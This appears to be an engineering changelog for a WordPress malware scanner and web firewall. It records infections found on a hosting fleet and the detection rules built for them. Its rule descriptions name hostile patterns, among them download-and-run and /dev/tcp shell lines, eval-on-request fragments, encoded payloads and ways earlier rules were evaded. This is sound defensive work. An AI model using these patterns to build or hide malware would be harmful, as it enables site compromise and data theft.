  - DB: a ClickFix page kept in a post, option or widget
    (`DB.Phishing.ClickFix.FakeVerification`, category `phishing`; the
    cleaner refuses it: the whole value is the page). `scanner.ClickFixPage`.
  - `.htaccess` cloaking (`Htaccess.Hacked.SearchCloaking`): visitors from a
    search engine (HTTP_REFERER) sent to another site, or crawlers
    (HTTP_USER_AGENT) given another site or a PHP doorway. Not: target `-`
    (LiteSpeed Cache's crawler vary), prerender services, `%{HTTP_HOST}`
    targets, negated conditions, mobile redirects, hotlink/bad-bot blocks,
    index.php. The cleaner drops these groups (`kitGroups`, with the
    ClickFix redirect) and keeps the site's rules.
  - Audit: `persistence` (authorized_keys changed in 7 days - key comments
    only, never key material; systemd user units; a shell profile line that
    downloads and runs, decodes and runs, or opens /dev/tcp; at jobs of
    hosting accounts), `world_writable` (0777 folders in webroots, sticky
    ones not), `exposed_repo` (a .git repository with config in a website).
  - WAF, watch until approved: 7700606 base64 PHP command in a cookie
    (no logged-in exception: a fake cookie would bypass it), 7700607 POST to
    an image, icon or stylesheet (polyglot shells).
  - 0.24.1 (in this part): chattr +i shells quarantined; quarantine week.
  - Open, moved to part 3: card-skimmer and blockchain-loader script
    families (files and DB).
  Tests: `TestDBClickFixPage`, `TestFleetHtaccessCloaking`,
  `TestPersistenceAndWritableFolders`, `TestCookieShellRule`.
  - **Rollback**: `backup-0.24.1`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.
- **Release 0.24.1: quarantine kept a week, then deleted; locked shells
  quarantined** (2026-10-30).
  - Owner's rule: a quarantined file older than `quarantine_days` (7) is
    deleted, also what was quarantined before 0.23.31 (that release's
    grace week is gone), and the next ones as they age. 20,000 files a
    round; rounds an hour apart while a backlog is left (business300 held
    560,000), else 6 hours (`pruneOld` reports the backlog).
  - Kits lock their shells (and the folder) with chattr +i so the move
    fails with EPERM and the file stayed "detected". Quarantine and delete
    now clear the immutable and append-only flags of the file (they stay
    cleared) and of its folder for the move only (put back after: an admin
    may lock a folder on purpose). `pinned.unlocked`; the folder handle is
    O_PATH, so it is reopened for the ioctl.
  Tests: `TestQuarantineKeptAWeek`, `TestQuarantineLockedFile`.
  - Checked on the fleet after 0.24.0: all 17 servers on 0.24.0; RADb
    reachable (trusted lists from RADb refreshed); server1's audit has no
    stack_cve item (panel, LiteSpeed, Exim, Roundcube patched). Admin and
    plugin watch report with each site's next CMS scan (server1: every 72 h).
  - **Rollback**: `backup-0.24.0`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.
- **Release 0.24.0: security plan part 1 - stop the attack chains seen on
  the fleet** (2026-10-30; plan in `docs/SECURITY_PLAN.md`, four parts,
  each released and installed before the next).
  - **Admin watch** (`cms/admins.go`, with the DB scan): per site,
    `WP.Admin.New` (not in the site's baseline; at the first read, one
    registered in the last 30 days other than the first user),
    `WP.Admin.Suspicious` (adm + random, a hex tail, a look-alike of admin,
    mail at example.*/.local/wordpress.org), `WP.Admin.Farm` (more than 20
    such, or over 50 admins: one summary row and 20 named rows). Baseline
    table `cms_admins`, never learned again: a new admin stays reported
    until archived or demoted. Nothing is changed in the site; the DB
    cleaner refuses these rows.
  - **Plugin watch** (`cms/pluginwatch.go`): `WP.Plugin.NewUnknown` (after
    the first listing, not on wordpress.org or claiming a version newer than
    it), `WP.Plugin.TimestampClone` (`name_<unix time>`). Baseline table
    `cms_plugin_base`. Realtime tells it within 2 minutes when a folder
    appears in `wp-content/plugins` (`Realtime.OnPluginDir`, no updates or
    saving at that time).
  - **Logins from hosting networks** (`captcha.hosting_login`, default on;
    `hostnets`): ~40 hosting/cloud/VPS AS numbers, routes from RADb daily
    (wide or nested routes dropped, at most 60,000), file
    `captcha-hosting.txt`; rule 7700069 marks visitors of the site login
    URLs (not xmlrpc.php) from those networks as CAPTCHA suspects, except
    `captcha-hosting-exempt.txt` (allowed/ignored/passed addresses, the
    fleet, the server's IPs) and trusted services. Needs the central
    CAPTCHA; sites behind Cloudflare are not covered (the address is
    Cloudflare's).
  - **Panel audit** (`audit/stack.go`, check `stack_cve`): cPanel < 11.136.0.32,
    LiteSpeed Enterprise < 6.3.7 (OpenLiteSpeed skipped), Exim < 4.99.2,
    Roundcube < 1.6.11 (1.5.x < 1.5.10). Read-only.
  Tests: `TestAdminWatch`, `TestAdminWatchBaseline`, `TestPluginWatch`,
  `TestHostingLoginRule`, `hostnets.TestRefresh`, `TestStackCVEs`,
  `TestRealtimeReportsNewPluginFolder`.
  - **Rollback**: `backup-0.23.42`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.
- **Release 0.23.42: plugins uploaded with known passwords; new links seen
  by realtime protection** (2026-10-30). server1, 2026-10-28: logins with
  passwords the attacker already had (each the first POST, a 302; no
  failed logins, so brute-force protection had nothing to count), then
  wp-admin's plugin uploader. None of the five files had a finding. New
  rules (`scanner/plugininject.go`, built from how each works):
  - `PHP.Backdoor.SelfHidingInjector` ("wp-warden"): removes its own entry
    from the plugin list unconditionally (`all_plugins`, unset
    plugin_basename(__FILE__)) and prints a script on front-end hooks, its
    tag cut in two or from a 20 KB base64 block. A plugin hidden by a
    setting (MainWP) or a white-label plugin with no visitor script is no
    finding.
  - `PHP.Injector.HiddenScriptURL` ("WP-CORE"): byte arrays turned into a
    URL by XOR with a key, loaded with wp_enqueue_script.
  - `PHP.Webshell.Uploader`: a page with its own upload form saving the
    file under the name it was sent with, checking neither the file nor
    the sender. `PHP.Webshell.FileManager`: file operations with
    open_basedir / disable_functions switched off from the script.
    `PHP.Obfuscated.EscapedInput`: request variables read by escaped names.
  - Realtime: symlink() makes a link without writing a file, so links were
    only found by full scans (the theft farm was made again after scan 50
    quarantined 231,822). IN_CREATE of a link now queues it, catch-up walks
    include links, and `ScanFile` judges a link (`scanLink`); a link an
    administrator restored or ignored is left alone.
  Tests: `TestFleetUploadedPluginCampaign`, `TestRealtimeCatchesNewLinks`
  (fails on 0.23.41). Real plugins incl. file managers, upload libraries,
  white-label and header/footer plugins: no new finding.
  Not engine work (owner's decision): `captcha.login_gate` is off on
  server1, so wp-login.php shows no human check; brute-force counts only
  failed logins.
  - **Rollback**: `backup-0.23.41`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.
- **Release 0.23.41: two old false positives found by a real-plugin scan**
  (2026-10-30). Before shipping the ClickFix rules, 34 real plugins and
  libraries close to them (security, CAPTCHA, login limit, 2FA, hide-login,
  cache, maintenance, copy-button, Cloudflare; 9,016 files) were scanned:
  0 from the new rules, 2 from older ones, both fixed in the engine:
  - `PHP.Backdoor.EvalInput` (and the same check for create_function and
    mail): a call name written in a string is no call (iThemes Security
    looks for `'eval('` in the request URI). `assert("eval($_POST..)")`
    is still caught (the outer call).
  - `PHP.Obfuscated.PackedOneLiner`: the long line and the eval must be
    inside PHP tags (`phpRegions`); Duplicator's installer page carrying
    minified jQuery in its HTML is no PHP one-liner. Packed PHP after HTML
    is still caught.
  Test: `TestFleetStringsAndHTMLAreNoCode` (fails on 0.23.40's engine).
  Test runs: `go test -p 1 ./...` (core's firewall tests share the host's
  iptables sets with other packages run at the same time).
  - **Rollback**: `backup-0.23.40`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.
- **Release 0.23.40: the ClickFix kit (fake Cloudflare human check)**
  (2026-10-30). server1 and server100: 365 fake plugin folders, 1,986
  files, one finding (its .user.ini). The kit shows logged-out visitors a
  Cloudflare look-alike that copies a command (PowerShell, msiexec, or
  `net use` of a WebDAV share) to the clipboard and tells them to press
  Windows+R (or Win+X, I) and Ctrl+V: the visitor runs the malware. New
  rules (`scanner/clickfix.go`, own rules built from how it works):
  - `Phishing.ClickFix.FakeVerification` (.php/.html/.js, mu-plugins too):
    a clipboard write, a Ctrl+V step, a Run box/PowerShell/terminal step and
    a human-check lure ("not a robot", "verify you are human", "Ray ID")
    together, tags removed first (steps are written `<b>Ctrl</b> + <b>V</b>`).
    A how-to with a copy button has no lure; a page with a CAPTCHA and a
    copy-coupon button has no paste step.
  - `Phishing.ClickFix.FakeClearance`: site code writing Cloudflare's own
    `cf_clearance` cookie (document.cookie / setcookie); reading it (cache
    plugins) is no finding.
  - `PHP.Backdoor.DNSTXTDeadDrop`: a TXT record of a fixed domain sent to
    any visitor (wp_ajax_nopriv_); lookups of a visitor's domain and
    admin-only checks are no finding.
  - `PHP.Backdoor.HiddenAdmin`: an administrator made or its password written
    into the users table (a hash in the file), hidden from the user list or
    counts. Temporary-login plugins (no hiding) and hide-user plugins (make
    no user) are no finding.
  - `PHP.Backdoor.LoginLockdown`: authenticate filter + password reset off +
    every REST login refused. No "uses a setting" exception (an attacker
    would add one call); a login policy never refuses REST to everyone.
  - `Htaccess.Hacked.CaptchaRedirect`: a catch-all redirect (home page, all
    pages or static files) to a captcha/challenge/cloudflare page with no
    cookie condition. In a WordPress root the cleaner drops these rules and
    the rules whose conditions name that page, keeps the rest, adds
    WordPress's rules. A maintenance page or a cookie-gated bot check is
    no finding.
  - `PHP.Dropper.HiddenPayload`: a hidden file of only base64 of deflated
    PHP (eval/base64_decode inside); `PHP.SEOSpam.RemoteDoorway`: a loader
    asking its host what to show, with the visitor's URI and a bot flag.
  Test: `TestFleetClickFixKit`. Evidence copies: 19 of 35 caught (the rest
  are images, CSS, overlay markup and a header-only plugin.php); real
  plugin corpora and WordPress core 0; evidence pack 36/101 unchanged; scan
  time unchanged. Not done: an alert for new administrator accounts (the
  agent does not read site databases).
  - **Rollback**: `backup-0.23.39`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.
- **Release 0.23.39: a packer slipped past 0.23.35's escape rule; a
  Telegram phishing page** (2026-10-29). The fleet review of quarantined
  files ("findings.recheck" on every server, each "no longer flagged" file
  looked at before restoring) found two holes:
  - `PHP.Obfuscated.CharEncoded` counted escape *runs* (five needed) since
    0.23.35; a packer that puts its whole hex-escaped payload in one string
    (goto flow, openssl_decrypt; business100 ajokaorg recommend.php) is one
    run. It now counts the escapes in runs that decode to text (40 needed);
    Wordfence's binary mask table and phpstan's byte ranges still count 0.
  - `Phishing.KitPage` for .php and .html: a page that reports visitors to
    api.telegram.org/bot and has a form asking for a one-time code, a
    password or a card, outside plugin, theme and vendor folders (a SumUp
    kit in wp-admin/sumup/web/, which the old mailer rule had flagged and
    a later fix let go).
  Restored after a look at each: Vafpress copies, Wordfence, phpstan,
  ForceUTF8 Encoding.php, Unyson, LayerSlider, EWWW binaries, phars,
  cPanel php.ini files, Really Simple Security, site contact forms. Kept:
  the SumUp kit and recommend.php. Rule for the review: a recheck verdict is
  the engine's opinion; a file that is no known library is opened first.
  - **Rollback**: `backup-0.23.38`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.

- **Release 0.23.38: inert PHP is really inert** (2026-10-29). A review of
  0.23.37's exceptions for abuse: a hidden "<?php return require 'x';"
  counted as inert (a string table) and escaped the planted-PHP rules. An
  inert file now has no include/require/eval, no `new`, no static call,
  no heredoc. Remaining, accepted trade-offs of 0.23.37 (other rules still
  see such files): readable goto labels, readable $GLOBALS names, a
  *whitelist* function of the file's own, an unanchored .htaccess lock
  without the kits' extension list.
  - **Rollback**: `backup-0.23.37`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.

- **Release 0.23.37: libraries quarantined by server1's full scan 62**
  (2026-10-29). Scan 62 (43.7 million files, 3,236 findings) found real
  infections (7 phishing collectors and kits, 28 casino/footer spam files,
  213 obfuscated loaders and fake plugins, Tiny File Manager and GSocket
  shells, UPX-packed "wpbooster" ELF files, 2,600+ kit .htaccess locks)
  and quarantined official code. 114 files were restored (owner's
  approval). Engine fixes, each with its abuse case kept caught
  (`TestFleetLibrariesOfScan62`, `TestFleetAppHtaccessLock`):
  - `Htaccess.Hacked.PHPLock`: a lock without the kits' extension list
    that allows names by ending (phpList admin/.htaccess) is no finding;
    the kits' locks (py|exe, mixed-case PHP, .suspected, ^(…)$ names) stay.
  - `PHP.Obfuscated.CharEncoded`: escape runs count only when they decode
    to text (Wordfence wf-waf utils.php's IPv6 mask table is binary).
  - `PHP.Backdoor.DynamicCall`: a request-named function checked by the
    file's own *whitelist*/*allowed* function first (Vafpress in JNews and
    Rehub). in_array() is no check (the backdoor writes the list).
  - `PHP.Backdoor.FileDropper`: not in a large (>20 KB) admin file that
    checks nonces or capabilities and uses no chr() or hard decoder
    (LayerSlider actions.php).
  - `PHP.Backdoor.PregReplaceEval`: /e with a fixed replacement that wraps
    the match in code (SquirrelMail charsets, SitePad); a replacement that
    is the match itself, names a command or decoder, or a subject from the
    request (also through a variable) stays.
  - `PHP.Backdoor.CommandInjection`: $_SERVER['argv'/'argc'] is no web
    input (Symfony build and test scripts).
  - `PHP.Obfuscated.GotoFlow`: not when 90% of the labels are long words
    (generated routers).
  - `PHP.Backdoor.GlobalsDispatch`: not when every $GLOBALS call uses a
    readable name (phpxmlrpc's saved error handler).
  - `PHP.Obfuscated.CharDecoder` without eval: the chr()/xor build must be
    within 1,500 bytes of the variable call (Unyson's random string).
  - `PHP.Obfuscated.HaltCompilerPayload`: extensionless phars (phpunit
    tools/composer, ~/composer) are opened like .phar files.
  - Planted PHP: inert files (first statement exit/die, or only `return`
    of a string table: LiteSpeed Cache .litespeed_conf.php, PicoFeed
    rules) and the exact names .stubs.php, .sami.php, .psysh.php (prefix
    matching would have let .stubs_<hex>.php through).
  - CodeInNonScript: a weak sign in a Perl/Python/shell program (#! line)
    is no finding (SquirrelMail conf.pl); a malicious verdict stays.
  - `PHP.Config.AutoPrepend`: Really Simple Security's
    wp-content/advanced-headers.php with its marker.
  - Weak JS signs inside node_modules (js-beautify's unpackers).
  Left quarantined for a look: GoDaddy's mu-plugin system-plugin-worker
  functions.php (EvalDecodedPayload, AI unsure), Adminer as
  wp-includes/check_db.php (planted), rehub-framework.zip.
  Note: server1 quarantines suspicious files too, so a "suspicious"
  downgrade is no fix there; a legit case must be no finding.
  - **Rollback**: `backup-0.23.36`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.

- **Release 0.23.36: the kit rules no longer slow scans down** (2026-10-28).
  server1's full scan ran at about 280 files a second (595 before
  0.23.34). The agent's profile showed regexp's NFA (`machine.add`,
  `unicode.SimpleFold`) on top: 0.23.34's kit rules ran their
  case-insensitive regular expressions on every PHP and HTML file. A
  timing over 3,000 plugin and core files plus 200 large HTML pages: the
  kit rules took 13.6 s of a 27 s analysis, the place rules 4.7 s. Each
  rule now first checks its plain words (bytes.Contains: "t.me/s/",
  "all_plugins", "/api/links", the string-piece and `$var_` counts, a
  Telegram word, a casino word, a ".php" a page names) on one pooled
  lowercase copy; the regular expressions run only on files that have
  them. Now 0.8 s and 0.03 s, same detections (evidence 36 of 101, the
  plugin and core corpus clean, all tests).
  Keep it so: a new content rule starts with a plain-word check.
  - **Rollback**: `backup-0.23.35`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.

- **Release 0.23.35: false positives of server1's full scan** (2026-10-28).
  Full scan 59 found 9,793 files after 8 of 1,498 accounts; the owner had
  it stopped. All were wrong:
  - 9,790 `PHP.Planted.HiddenFile` (suspicious; the signature had paused
    itself): macOS AppleDouble files (`__MACOSX/…/._Kernel.php`, magic
    00 05 16 07, metadata of a Mac archive, no code) and PsySH's
    `.psysh.php` fixture. The planted-PHP rules skip AppleDouble content;
    `.psysh` joins the developer dotfiles. A "._" name with real PHP in it
    is still found.
  - `PHP.Loader.HiddenInclude` (quarantined) on PHP-CS-Fixer's
    `.php-cs-fixer.tests.php` and `.dist.php` (they require
    `.php-cs-fixer.common.php`): an include of a developer dotfile is no
    hidden include.
  - `PHP.Obfuscated.CharEncoded` (quarantined) on phpstan's
    ConstExprStringNode.php: a regex of byte ranges (`[\x00-\x08]`) and an
    `assert(strlen(…) === 1)`. Hex and octal escapes now need five runs of
    four or more ("\x65\x76\x61\x6c"), which encoded code has and byte
    ranges do not.
  The three quarantined files were restored. Test:
  `TestFleetMacMetadataAndDevFiles` (fails on 0.23.34, five cases). After
  the update: `findings.recheck_apply` on server1 clears the stale
  findings, then the full scan can run again.
  - **Rollback**: `backup-0.23.34`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.

- **Release 0.23.34: phishing kits, casino spam, fake plugins** (2026-10-28).
  server1's evidence pack (101 files: a Mercantil bank phishing kit, casino
  SEO doorways, EtherHiding fake plugins, "woocommerce_inputs" loaders, a
  C2 address file) had no finding. New rules in `scanner/kits.go`, all our
  own, built from how each family works:
  - `PHP.Obfuscated.SplitStrings`: 40+ string pieces ('wp'.'_fo') with
    add_action (the fake plugins' inc/class-handler.php);
  - `PHP.Obfuscated.HashNames`: 20+ md5-named identifiers, or 10+ with a
    network fetch (woocommerce-load.php);
  - `PHP.Backdoor.TelegramDeadDrop`: reads a t.me/s/ channel page and adds
    users or includes code; `PHP.Backdoor.HiddenPluginLoader`: hides itself
    from the plugin list and its action links, downloads, writes and
    includes code (the older woocommerce_inputs.php);
  - `PHP.SEOSpam.RemoteFooterLinks`: /api/links fetched without TLS checks
    and printed in the footer (fhelpers.php);
  - `Phishing.Collector.Telegram`: Telegram bot settings, the visitor's
    address or browser and three kinds of secret with a card or bank login
    among them (a one-time-code plugin sending by Telegram stays clean);
    `Phishing.KitPage`: an HTML page naming a sibling script that is such a
    collector;
  - `HTML.SEOSpam.HiddenGambling`: an element hidden by its own style
    (clip, 1px, far off screen; not display:none, which themes use for
    menus) holding 15+ links and 10+ casino terms;
    `PHP.SEOSpam.HiddenGamblingPrinter`: a mu-plugin printing such a
    sibling .html in the footer; `HTML.SEOSpam.GamblingDoorway`: a static
    .html named for casino offers, outside wp-content, copying the site's
    WordPress page (5+ wp-content references) with 40+ casino terms;
  - `Dropper.Base64URL`: an extensionless 32-hex-named file holding only a
    base64 http(s) URL.
  Evidence: 36 of 101 files now found (every kit, plugin and loader's
  working file; the rest are images, CSS, readme and data). Elementor,
  Yoast, LiteSpeed Cache, MainWP Child, Contact Form 7, WP Mail SMTP,
  the Stripe gateway, the WordPress importer and WordPress core: no
  finding. Test: `TestFleetPhishingCasinoAndLoaders` (inert fixtures and
  look-alikes).
  - **Rollback**: `backup-0.23.33`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.

- **Release 0.23.33: fixes from three server audits** (2026-10-27). The
  owner's server assistant audited business200, server1 and business500.
  Checked against the code; fixed what was right:
  - wp-cli ran as the site owner without a HOME (the agent's environment
    under systemd): "mkdir '/.wp-cli/cache/': Permission denied", 326
    failed updates on business500. `wpEnv` (cms) sets the owner's HOME
    (or HOME=/tmp and no cache). Test `TestWPCLIHome`.
  - The CMS scan ran a new site's automatic updates before saving it, and
    wp-cli looks the owner up in the list: "WordPress site not found (run
    a CMS scan first)", 1,073 times on business500. Saved first now. Test
    `TestNewSiteSavedBeforeUpdates`.
  - CAPTCHA server: client errors ("http2: server: error reading preface
    from client …", GOAWAY, connection errors) are counted
    (`ClientErrors`), not logged (server1: 122,251 lines, 95 MB).
    Test `TestCaptchaClientNoiseNotLogged`.
  - WAF events kept 35 days (`wafEventDays`), not with the logs' 60:
    business500 had 4 million rows in 18 days (1.1 GB database).
  - Not right (left as is): firewall "dead chains" (XPGUARD_CTRY is jumped
    to only with blocked countries; XPGUARD_EXEMPT holds the port filter's
    rules, off; banned addresses' web traffic is reset/redirected before
    XPGUARD_TBAN); AI restore loop (the AI has not restored files since
    0.23.8; the log lines were older); "no log rotation" (the agent
    rotates agent.log itself); exit status 3 (the self-update's restart,
    must stay a failure for Restart=on-failure); the WooCommerce
    "LanguageFactory.php" (a 631-byte PHP in a JS asset folder that no
    plugin checksum matches: a dropper); localhost SQLi probe returning
    200 (the server's own addresses are not inspected); CAPTCHA ports
    listening publicly (the firewall redirects visitors to them);
    PK in ignored_countries (owner's policy).
  - Open, owner to decide: reinfection escalation (a file coming back
    1,000+ times; auto-suspend is off), restoring an official plugin
    file the scanner quarantined (Elementor on 2 business500 sites),
    CRS anomaly threshold 10 at level normal, `max_file_size_mb` 10 (PHP
    over it is read at both ends already).
  - **Rollback**: `backup-0.23.32`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.

- **Release 0.23.32: same-site relaxations without macros (LiteSpeed)**
  (2026-10-27). joomlashares.com (business600, joomlash, behind
  Cloudflare): Joomla Global Configuration saves were still refused on
  2026-10-26 15:57-16:08 UTC, after 0.23.28 (930120 + 932160, and 941100
  + 941160; score 10). The remaining LiteSpeed-only link in the admin-area
  lift (7700058) was the Host comparison `TX:1 "@streq
  %{REQUEST_HEADERS.Host}"`; the session lift (7700044) used the same kind
  (`%{tx.xg_host}`). Inferred, not proven on a LiteSpeed engine.
  - `adminAreaSetup`: Referer in the admin area (no capture), same site from
    the browser's `Sec-Fetch-Site: same-origin` (already required).
  - `sessionSetup`: a second rule `IDSessionSite+1000` (7701044):
    `Sec-Fetch-Site: same-origin` + a session cookie read from the Cookie
    header, not WordPress or WooCommerce, not a /wp- path; same threshold
    30 and the same XSS cap afterwards.
  - The customer asked for the WAF off on /administrator/ and for the
    origin to accept only Cloudflare: not done (owner's decision; the
    server's address is shared by every account, so a firewall rule cannot
    do it per account; per site it is `.htaccess` / LiteSpeed access
    control). The site gets daily front-end attacks the WAF blocks.
  - Tests: `TestAdminAreaReadsCookieHeader` (no macro, session rule);
    Apache `TestAdminAreaSavesWithoutRuleRemoval` (Global Configuration).
  - **Rollback**: `backup-0.23.31`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.

- **Release 0.23.31: hidden and logs-folder PHP; quarantine kept a week**
  (2026-10-26).
  - business100: the owner's server assistant (another tool, root shell)
    cleaned two SEO doorway farms (sahibsul, bashopco) and 9 infected
    accounts, moving files to /root/malware-quarantine-serverwide-20261026
    (not xPGuard's quarantine). xPGuard had no finding for sahibsul or
    bashopco. From its report: dormant copies `.sys_<hex>.php`,
    `.sess_<hex>.php`, `.tmp_<hex>.php`, `.cache_<hex>.php` (mode 000),
    restore scripts in `~/logs/` (cache_gc.php, restore_config.php), a
    `.sitemap_indo.php` generator, `/* SC_WC */` in wp-config.php, rogue
    admins (bot@local.invalid …) and casino spam posts. Its spam-post
    cleanup trashed legit posts too (restored by it).
  - `plantedByName` (scanner/planted.go, PHP only, after known-good and
    hash checks): PHP in `~/logs/` → `PHP.Planted.InLogsFolder` (virus);
    hidden PHP named by random hex → `PHP.Planted.HiddenRandomName`
    (virus); hidden PHP with mode 000 → `PHP.Planted.HiddenDormant`
    (virus); other hidden PHP → `PHP.Planted.HiddenFile` (suspicious, the
    AI looks). Developer dotfiles (`.php*`, `.rector*`, `.phan*`,
    `.psalm*`) and `.env*.php` stay alone. The mode is read only for
    hidden files. Recheck keeps `PHP.Planted.*`.
  - Not covered yet (need content or the database): the SC_WC wp-config
    injection, rogue admin accounts, spam posts (research items M3, I4).
  - Quarantine retention (owner): `scanner.quarantine_days`, default 7,
    separate from `keep_days` (logs, 60). `pruneOld` deletes quarantined
    files (and kept originals of trimmed/cleaned files) older than that,
    20,000 per 6-hour round; on a server's first round after the update it
    starts a one-week grace (kv `quarantine_week_since`), so files already
    in quarantine can still be restored that week. Settings » Virus
    Scanner: "Keep quarantined files for".
  - Tests: `TestFleetHiddenAndLogsPHP` (fleetfp_test.go, inert fixtures),
    core `TestQuarantineKeptAWeek`.
  - **Rollback**: `backup-0.23.30`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.
    Files the retention already deleted do not come back.

- **Release 0.23.30: LiteSpeed restarts at least 90 s apart, also after an
  agent update** (2026-10-26). Owner: after recent updates some LiteSpeed
  servers filled with "nobody" processes and the load went up until they
  were killed. An update restarts the agent; `lastReload` started at zero,
  so the reload gaps did not apply, and in the first minute the WAF start
  (`Run` → Apply), the portal's rule sync (wafsync → Apply) and the CAPTCHA
  settings (central → Apply) could each run `lswsctrl restart`. A graceful
  LiteSpeed restart keeps the old processes until their connections end:
  several restarts close together stack generations of them. Not seen in
  logs (no restart log in the portal); inferred from the code.
  - `install` (waf/install.go): LiteSpeed restarts are at least
    `LiteSpeedMinGap` (90 s) apart; a sooner one is scheduled once
    (`deferred`, everything meanwhile in one restart); a change someone
    made (`modeNow`) waits up to `LiteSpeedNowWait` (45 s), else is
    scheduled; a solved CAPTCHA keeps its own 30 s gap. The last reload is
    kept in kv `waf_last_reload` across agent restarts (`loadLastReload`).
    Apache (graceful re-read) is unchanged.
  - Test: `TestLiteSpeedRestartsSpacedOut` (reloadgap_test.go).
  - Not changed: on servers with many CAPTCHA solves LiteSpeed still
    restarts up to every 30 s for passes; watch for load there.
  - **Rollback**: `backup-0.23.29`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.

- **Release 0.23.29: wp-cli without the site's plugins; CMS checks at night,
  slowly** (2026-10-26).
  - brandaville.com (business100, brandavi): every plugin update from CMS
    Threat Alerts failed with the site's own fatal error (Elementor Pro
    2.7.2 with Elementor 4.1.4; the site shows "There has been a critical
    error"; Elementor had no known vulnerability, so xPGuard did not
    update it). `wpArgv` (cms/cms.go) runs wp-cli with `--skip-plugins
    --skip-themes` for every command (updates, core download,
    deactivation), so a broken site can still be updated.
  - Owner's request: CMS checks only at night, very slow. `nightHour` is
    2:00-6:00 (scan schedule time zone, Asia/Karachi on the fleet).
    "Scan now" (agent `cms.scan`) queues a full scan for the next night
    (`RequestScan`, kv `cms_scan_requested`; button "Scan tonight",
    `cms.status.scan_requested`). The daily `VulnPass` runs in the night
    window too. Between sites `slowDown`: wait for load per CPU < 0.7 (up
    to 2 min), then 2 s. A single update from the portal refreshes that
    site only (`RefreshSite`), no longer a full scan. Bulk updates and
    single updates still run when asked.
  - Seen: brandaville.com has 4 foreign PHP files in core
    (`wp-admin/includes/class-wp-page-thXuMD.php`, `.../medias.php`,
    `wp-includes/customize/class-wp-customize-filters-setting.php`,
    `wp-includes/wp-class.php`) without a scanner finding; content not
    seen. Owner informed.
  - Tests: cms `TestWPCLISkipsSiteCode`, `TestCMSScanAtNight`.
  - **Rollback**: `backup-0.23.28`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.

- **Release 0.23.28: Joomla (and other) admin saves on LiteSpeed**
  (2026-10-26). joomlashare.ir (business600, LiteSpeed, account joomlash):
  jDownloads, RSMembership and File Explorer saves in /administrator/
  refused by CRS 949110 (score 10-30: 941100, 932230/932250, 932120,
  933120 …) from 2026-10-19 to 10-25, the owner's address even banned
  ("15 WAF blocked"). The admin-area lift (7700058, `adminAreaSetup`) and
  the admin-panel exclusion (7700018) tested `&REQUEST_COOKIES "@gt 0"`;
  LiteSpeed's engine does not fill the cookie collections reliably (as
  with WordPress login cookies, 0.22.6), so they never matched there; the
  Apache test (TestAdminAreaSavesWithoutRuleRemoval) passed all along.
  Both now read the Cookie header (`[^\s;=]+=[^\s;]`). Not verified on a
  LiteSpeed engine here: confirm with the customer's next save.
  - The same site gets front-end code-injection attempts daily
    (`{source}<?= … ?>{/source}` in feed URLs, dropping 41091a89b87e.php):
    blocked; the customer was told not to switch the WAF off.
  - business600's `waf.whitelist_domains` lists the customer's domains:
    that only removes xPGuard's own rules (7700003-7709999), not the CRS.
  - Tests: `TestAdminAreaReadsCookieHeader`; Apache
    `TestAdminAreaSavesWithoutRuleRemoval` (jDownloads save, empty cookie,
    front-end injection).
  - **Rollback**: `backup-0.23.27`; agents: `cp -a /opt/xpguard/bin/xpguard-agent.prev /opt/xpguard/bin/xpguard-agent && systemctl restart xpguard-agent`.

- **Release 0.23.27: PHP planted in WordPress core folders** (2026-10-26).
  `/home/nutrishoppk/Old-files hmy` (business200 websoulhost) had
  `worksec.php` in 42 core folders (CMS core check: "unknown"); a path
  scan (id 180, 39,199 files) found nothing: each copy's content passed the
  content rules. Content not looked at (no finding to read it from).
  - `scanner/planted.go` `plantedInCore` (in `contentVerdict`, after the
    known-good and hash checks, PHP only): WordPress keeps no PHP in
    `wp-admin/css`, `wp-admin/images`, `wp-includes/css`,
    `wp-includes/images` (`coreAssetDirs`; not `wp-includes/fonts`, which
    has PHP since 6.5). A name there with copies in 3 or more other core
    folders (`coreDirs`) is `PHP.Planted.WordPressCoreSpray` (virus), every
    copy in every core folder; one there alone is
    `PHP.Planted.WordPressCoreAssets` (suspicious, the AI looks). Only a
    WordPress site (wp-includes/version.php). Files elsewhere in core cost 4
    lookups. Droppers found are remembered 24 h (`sprayed`) so the last
    copies stay caught while the others are quarantined. Recheck keeps
    `PHP.Planted.*` (judged by place, not content).
  - Test: `TestFleetPlantedInWordPressCore` (fleetfp_test.go, inert fixture).
  - After the agent update: a path scan of that folder.
